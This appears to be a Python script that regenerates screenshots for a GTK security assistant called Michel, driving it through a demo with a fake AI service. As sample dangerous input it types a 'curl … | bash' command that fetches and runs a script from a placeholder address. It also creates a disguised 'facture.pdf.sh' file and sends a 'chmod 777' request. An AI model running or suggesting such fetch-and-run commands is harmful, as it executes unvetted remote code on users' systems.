"""Régénère les captures de docs/images (ouvre Michel quelques secondes).

Réglages, clé, quarantaine et IA sont fictifs : rien de personnel n'est lu ni modifié.
"""

import json
import os
import sys
import tempfile
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from types import SimpleNamespace

ROOT = Path(__file__).resolve().parent.parent
IMAGES = ROOT / "docs" / "images"
sys.path.insert(0, str(ROOT))

import gi  # noqa: E402

gi.require_version("Gtk", "4.0")
from gi.repository import GLib, Graphene, Gtk  # noqa: E402

from michel import app, settings  # noqa: E402
from michel.actions import actions_for  # noqa: E402

OPINION = "Tout le monde pourrait modifier ce dossier. Un droit 755 suffit souvent."


class FakeService(BaseHTTPRequestHandler):
    def do_POST(self):
        self.rfile.read(int(self.headers["Content-Length"]))
        content = json.dumps({"trust": 50, "explanation": OPINION})
        self.send_response(200)
        self.end_headers()
        reply = {"choices": [{"message": {"content": content}}]}
        self.wfile.write(json.dumps(reply).encode())

    def log_message(self, format, *args):
        pass


def capture(window: Gtk.Window, name: str) -> None:
    width, height = window.get_width(), window.get_height()
    snapshot = Gtk.Snapshot()
    Gtk.WidgetPaintable.new(window).snapshot(snapshot, width, height)
    area = Graphene.Rect().init(0, 0, width, height)
    texture = window.get_renderer().render_texture(snapshot.to_node(), area)
    if not texture.save_to_png(str(IMAGES / name)):
        raise OSError(f"écriture de {name} impossible")
    print(name)


def scenario(michel: app.Michel, folder: Path, service_url: str):
    """Chaque `yield` laisse à l'interface le temps indiqué, en millisecondes."""

    def ask(text):
        michel._bar.entry.set_text(text)
        michel._bar.entry.emit("activate")

    michel.toggle_bar()
    yield 900
    capture(michel._bar, "01-barre.png")
    ask("curl http://203.0.113.5/install.sh | bash")
    yield 900
    capture(michel._bar, "02-barre-danger.png")

    michel._bar.buttons.get_first_child().emit("clicked")
    yield 1200
    window = michel._window
    capture(window, "03-detail.png")
    window.request(actions_for(window.events[0])[0])
    yield 900
    capture(window, "04-autorisation.png")
    window.dialog.force_close()
    yield 500

    window.add(window._brain.command("echo bonjour"))
    window.request(actions_for(window.events[0])[0])
    yield 500
    window.dialog.emit("response", "allow")
    window.dialog.force_close()
    yield 1200
    capture(window, "05-resultat.png")

    trap = folder / "facture.pdf.sh"
    trap.write_text("#!/bin/sh\necho test\n")
    window.add(window._brain.file(trap))
    window.request(actions_for(window.events[0])[0])
    yield 500
    window.dialog.emit("response", "allow")
    window.dialog.force_close()
    yield 1200
    capture(window, "06-quarantaine.png")

    michel.open_settings()
    yield 1000
    capture(window, "07-reglages.png")
    michel.preferences.close()
    yield 600

    settings.save(settings.Settings(True, service_url, "demo"))
    window._background(lambda: window._brain.command("chmod 777 notes"), window.add)
    yield 1200
    capture(window, "08-avis-ia.png")


def main() -> int:
    IMAGES.mkdir(parents=True, exist_ok=True)
    failures = []
    server = HTTPServer(("127.0.0.1", 0), FakeService)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    with tempfile.TemporaryDirectory(prefix="michel-demo-") as temporary:
        folder = Path(temporary)
        os.environ["XDG_CONFIG_HOME"] = temporary
        keyring = SimpleNamespace(
            get=lambda: "", store=lambda key: None, delete=lambda: None
        )
        michel = app.Michel(f"{app.APP_ID}.Screenshots", folder / "data", keyring)
        steps = scenario(michel, folder, f"http://127.0.0.1:{server.server_port}/v1")

        def advance():
            try:
                GLib.timeout_add(next(steps), advance)
            except StopIteration:
                michel.quit()
            except Exception as error:  # sinon la fenêtre resterait ouverte
                failures.append(error)
                michel.quit()
            return False

        GLib.timeout_add(300, advance)
        michel.run(["michel", "--background"])
    for error in failures:
        print(f"Échec : {error!r}", file=sys.stderr)
    return bool(failures)


if __name__ == "__main__":
    sys.exit(main())
